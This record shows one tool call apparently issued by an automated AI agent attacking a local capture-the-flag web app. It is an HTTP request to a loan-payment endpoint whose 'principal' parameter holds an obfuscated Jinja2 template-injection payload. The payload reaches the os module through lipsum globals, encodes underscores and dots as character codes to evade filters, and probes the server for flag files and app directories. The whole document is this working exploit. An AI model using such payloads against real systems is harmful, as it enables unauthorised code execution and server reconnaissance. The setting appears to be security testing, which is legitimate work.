# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw6XWA.-pXM_J7ojnEk0vZ0YmxM4Ok5UlI"},"max-body-size":400,"max-requests":10,"method":"GET","query":{"payment":"100","principal":"{{params(p)}}","term":"60"},"timeout":20,"url":"http://127.0.0.1:32971/total_loan_payments","variables":{"p":["{% if lipsum|attr(\"%c%cglobals%c%c\"%(95,95,95,95))|attr(\"get\")(\"os\")|attr(\"path\")|attr(\"exists\")(\"/app/static\") %}1{% else %}0{% endif %}{% if lipsum|attr(\"%c%cglobals%c%c\"%(95,95,95,95))|attr(\"get\")(\"os\")|attr(\"path\")|attr(\"exists\")(\"/app/templates\") %}1{% else %}0{% endif %}{% if lipsum|attr(\"%c%cglobals%c%c\"%(95,95,95,95))|attr(\"get\")(\"os\")|attr(\"getcwd\")()==\"/app\" %}1{% else %}0{% endif %}{% if lipsum|attr(\"%c%cglobals%c%c\"%(95,95,95,95))|attr(\"get\")(\"os\")|attr(\"path\")|attr(\"exists\")(\"/flag\") %}1{% else %}0{% endif %}{% if lipsum|attr(\"%c%cglobals%c%c\"%(95,95,95,95))|attr(\"get\")(\"os\")|attr(\"path\")|attr(\"exists\")(\"/app/flag\") %}1{% else %}0{% endif %}{% if lipsum|attr(\"%c%cglobals%c%c\"%(95,95,95,95))|attr(\"get\")(\"os\")|attr(\"path\")|attr(\"exists\")(\"/flag\"~(\"%c\"%46)~\"txt\") %}1{% else %}0{% endif %}{% if lipsum|attr(\"%c%cglobals%c%c\"%(95,95,95,95))|attr(\"get\")(\"os\")|attr(\"path\")|attr(\"exists\")(\"/app\"~(\"%c\"%46)~\"txt\") %}1{% else %}0{% endif %}"]}},"identifier":"probe_paths_multibit"}
```

